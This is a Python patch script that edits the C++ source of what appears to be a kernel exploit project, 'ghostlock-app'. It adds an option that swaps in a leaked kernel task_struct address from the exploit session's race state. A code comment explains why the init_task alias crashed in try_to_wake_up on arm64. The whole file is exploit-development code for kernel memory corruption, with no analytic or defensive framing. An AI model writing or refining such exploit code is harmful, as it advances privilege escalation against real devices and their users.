p = r"ghostlock-app\src\core\route\select_stack_route.cpp"
s = open(p, encoding='utf-8', newline='').read()
nl = "\r\n" if "\r\n" in s else "\n"

old = nl.join([
    "                {8, (std::getenv(\"GLK_TASK_INIT\") != nullptr",
    "                         ? clean_alias(0x036f4980ULL)",
    "                         : (std::getenv(\"GLK_POISON\") != nullptr",
])
assert old in s, "task word not found"

new = nl.join([
    "                /* GLK_TASK_OWNER uses the real owner task_struct that the",
    "                 * harness already leaked (session.race.owner_task).  The",
    "                 * direct-map alias of init_task is not the real one: waking it",
    "                 * faults in try_to_wake_up+0x68 on a NULL field (ldr x8,[x8,#8]",
    "                 * with x0 = ffffff80036f4980 in the pstore registers). */",
    "                {8, (std::getenv(\"GLK_TASK_OWNER\") != nullptr",
    "                         ? static_cast<uint64_t>(",
    "                                   session::g_exploit_session.race.owner_task.load())",
    "                     : std::getenv(\"GLK_TASK_INIT\") != nullptr",
    "                         ? clean_alias(0x036f4980ULL)",
    "                         : (std::getenv(\"GLK_POISON\") != nullptr",
])
s = s.replace(old, new, 1)
open(p, 'w', encoding='utf-8', newline='').write(s)
print("GLK_TASK_OWNER added")
